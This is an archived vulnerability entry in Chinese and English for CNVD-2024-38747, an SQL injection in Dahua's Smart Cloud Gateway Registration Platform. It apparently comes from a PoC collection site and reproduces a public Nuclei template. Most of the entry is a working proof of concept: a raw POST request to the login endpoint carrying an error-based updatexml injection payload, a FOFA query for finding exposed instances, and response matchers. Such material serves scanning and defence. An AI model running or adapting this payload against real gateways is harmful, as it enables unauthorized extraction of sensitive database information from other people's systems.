---
title: 'CNVD-2024-38747: Zhejiang Dahua Smart Cloud Gateway Registration Platform - SQL Injection'
cve: ''
severity: 高危
type: ''
vendor: 大华
product: Zhejiang Dahua Smart Cloud Gateway Registration Platform
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cnvd/2024/CNVD-2024-38747.yaml
biupoc_url: https://poc.biu.life/ti/dOpInBijqQ8uxk95lBJyWFihK5B8MUbZhaCAkWQzFUnQwtqQOfG0jrT98a33UlWEtZgmO9S4-HYwWIbBBY6NASAoZHUYxy4Bq1VApM1BvuzhDaBa5k7hHMoLdMcYadxu5LjhHk0vSOsA0YTInxqL
references:
- https://www.cnvd.org.cn/flaw/show/CNVD-2024-38747
- https://pentest-tools.com/vulnerabilities-exploits/zhejiang-dahua-smart-cloud-gateway-registration-platform-sql-injection-cnvd-2024-38747_23762
- https://github.com/advisories/GHSA-264g-23wx-93mv
- https://nvd.nist.gov/vuln/detail/CVE-2025-34059
- https://vulncheck.com/advisories/dahua-smart-cloud-gateway-sql-injection
- https://s4e.io/tools/zhejiang-dahua-smart-cloud-gateway-registration-platform-sql-injection-cnvd-2024-38747
- https://www.sentinelone.com/vulnerability-database/cve-2025-34059/
- https://cvefeed.io/vuln/detail/CVE-2025-34059
---

# CNVD-2024-38747: Zhejiang Dahua Smart Cloud Gateway Registration Platform - SQL Injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/dOpInBijqQ8uxk95lBJyWFihK5B8MUbZhaCAkWQzFUnQwtqQOfG0jrT98a33UlWEtZgmO9S4-HYwWIbBBY6NASAoZHUYxy4Bq1VApM1BvuzhDaBa5k7hHMoLdMcYadxu5LjhHk0vSOsA0YTInxqL) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Zhejiang Dahua Smart Cloud Gateway Registration Platform
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Zhejiang Dahua Technology Co., Ltd. Smart Cloud Gateway Registration Management Platform has a SQL injection vulnerability, which can be exploited by attackers to obtain sensitive database information.

## PoC

```yaml
id: CNVD-2024-38747

info:
  name: Zhejiang Dahua Smart Cloud Gateway Registration Platform - SQL Injection
  author: s4e-io
  severity: high
  description: |
    Zhejiang Dahua Technology Co., Ltd. Smart Cloud Gateway Registration Management Platform has a SQL injection vulnerability, which can be exploited by attackers to obtain sensitive database information.
  reference:
    - https://blog.csdn.net/qq_39894062/article/details/142982815
  metadata:
    verified: true
    max-request: 1
    fofa-query: title="智能云网关注册管理平台"
  tags: cnvd,cnvd2024,sqli,dahua,vuln

variables:
  num: "999999999"

http:
  - raw:
      - |
        POST /index.php/User/doLogin HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded; charset=UTF-8

        username=1')and+updatexml(1,concat(0x7e,md5({{num}}),0x7e),1)--+&password=

    matchers:
      - type: dsl
        dsl:
          - 'contains_all(body,"md5({{num}})", "XPATH syntax error")'
          - 'status_code == 404'
        condition: and
# digest: 490a0046304402203208a4ddfcb6e5914af2a9e3e6cc8f42a8a7cf7d7e97dd70f39cbdfe11f830a302201c16ab5572bdd8ee1f0d73ab17b4cfcc84e4caaa8514ed113ac64fa73866234d:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_cnvd-2024-38747-zhejiang-dahua-smart-cloud-gateway-registration-platform-sql-injection.yaml`](../../pocs/2025/2025_cnvd-2024-38747-zhejiang-dahua-smart-cloud-gateway-registration-platform-sql-injection.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cnvd/2024/CNVD-2024-38747.yaml
- https://www.cnvd.org.cn/flaw/show/CNVD-2024-38747
- https://pentest-tools.com/vulnerabilities-exploits/zhejiang-dahua-smart-cloud-gateway-registration-platform-sql-injection-cnvd-2024-38747_23762
- https://github.com/advisories/GHSA-264g-23wx-93mv
- https://nvd.nist.gov/vuln/detail/CVE-2025-34059
- https://vulncheck.com/advisories/dahua-smart-cloud-gateway-sql-injection
- https://s4e.io/tools/zhejiang-dahua-smart-cloud-gateway-registration-platform-sql-injection-cnvd-2024-38747
- https://www.sentinelone.com/vulnerability-database/cve-2025-34059/
- https://cvefeed.io/vuln/detail/CVE-2025-34059
